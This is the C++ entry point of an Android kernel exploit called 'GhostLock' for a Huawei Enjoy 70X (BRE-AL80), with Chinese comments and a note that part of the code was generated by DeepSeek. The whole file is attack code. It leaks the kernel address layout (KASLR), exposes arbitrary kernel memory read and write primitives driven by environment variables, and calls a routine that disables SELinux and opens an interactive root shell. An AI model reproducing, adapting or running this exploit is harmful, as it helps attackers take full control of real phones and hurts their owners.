// 部分代码由deepseek生成
// GhostLock（CVE-2026-43499）for BRE-AL80（华为畅享70X）
#include <algorithm>
#include <sys/types.h>
#include <unistd.h>
#include <cstdlib>
#include <cerrno>
#include <csignal>
#include <fstream>
#include "tools.h"
#include "const.h"
#include "prim/prim.h"
#include "selinux/const.h"
#include "signal/sig_handler.h"
#include <cstring>
#include "poc/pocmodes.h"
using std::string, std::cout, std::endl;

int main(int argc, char **argv) {
    if (argc > 1 && !strcmp(argv[1], "--client")) return xyao_client_main(argc, argv);
    if (argc > 1 && !strcmp(argv[1], "--verify")) return xyao_verify_main();
    // XYAO POC 模式：把已验证的一整套运行参数设为默认（不覆盖用户已设的 env）
    if (getenv("XYAO_POC_CHECK") || getenv("XYAO_POC_SHELL") || getenv("XYAO_ROOT_MGR")) {
        setenv("FAST_WAKE_LOG", "1", 0);
        setenv("SHIFT_ALL", "80000", 0);
        setenv("DELTA", "0", 0);
        setenv("SKIP_ZERO_WRITE", "1", 0);
        setenv("E4C_NICE0", "1", 0);
        setenv("NO_GATE_LOG", "1", 0);
    }
    Print print("main");
    ptime();
    print("程序运行开始");
    //安卓环境强制启用真机方案，REAL=1
    if (access("/system/build.prop", F_OK) == 0) {
        setenv("REAL", "1", 1);
    }
    init_addrs(); //设置函数地址（包含kaslr泄露）
    // 诊断：只做 KASLR/perf 泄露，不构造原语也不消费悬垂 waiter。
    if (getenv("LEAK_ONLY")) return 0;
    //注册信号handler
    struct sigaction sa{};
    sa.sa_sigaction = (void (*)(int, siginfo_t *, void *))l11_tramp;
    sa.sa_flags     = SA_SIGINFO | SA_ONSTACK;
    sigemptyset(&sa.sa_mask);
    if (sigaction(SIGUSR1, &sa, nullptr) != 0) {
        print("信号 handler 注册失败");
        return 1;
    }

    const char *RL = getenv("READ_LINK"), *WL = getenv("WRITE_LINK"),
    *N = getenv("N"), *V = getenv("V"), *W = getenv("W");
    //读原语
    if (RL && N && W) {
        unsigned long rl = std::stoul(RL, nullptr, 16), n = std::stoul(N), w = std::stoul(W);
        std::vector<unsigned long> data;
        Prim::getInstance().read_rt(rl+slide, data, n, w);
        print("给定地址读取结果：");
        cout << std::hex;
        for (auto &e: data) {
            cout << e << ' ';
        }
        cout << endl;
        cout << std::dec;
    }
    //写原语
    else if (WL && V && W) {
        unsigned long wl = std::stoul(WL, nullptr, 16), v = std::stoul(V, nullptr, 16), w = std::stoul(W);
        Prim::getInstance().write_rt(wl + slide, v + slide, w);
        print("写入目标地址完成");
    }
    //交互式root shell
    else if (getenv("ROOTSHELL") || getenv("XYAO_POC_CHECK") || getenv("XYAO_POC_SHELL") || getenv("XYAO_ROOT_MGR")) hack_selinux_then_root();
    //读写原语自校验
    else selfCheck();
}
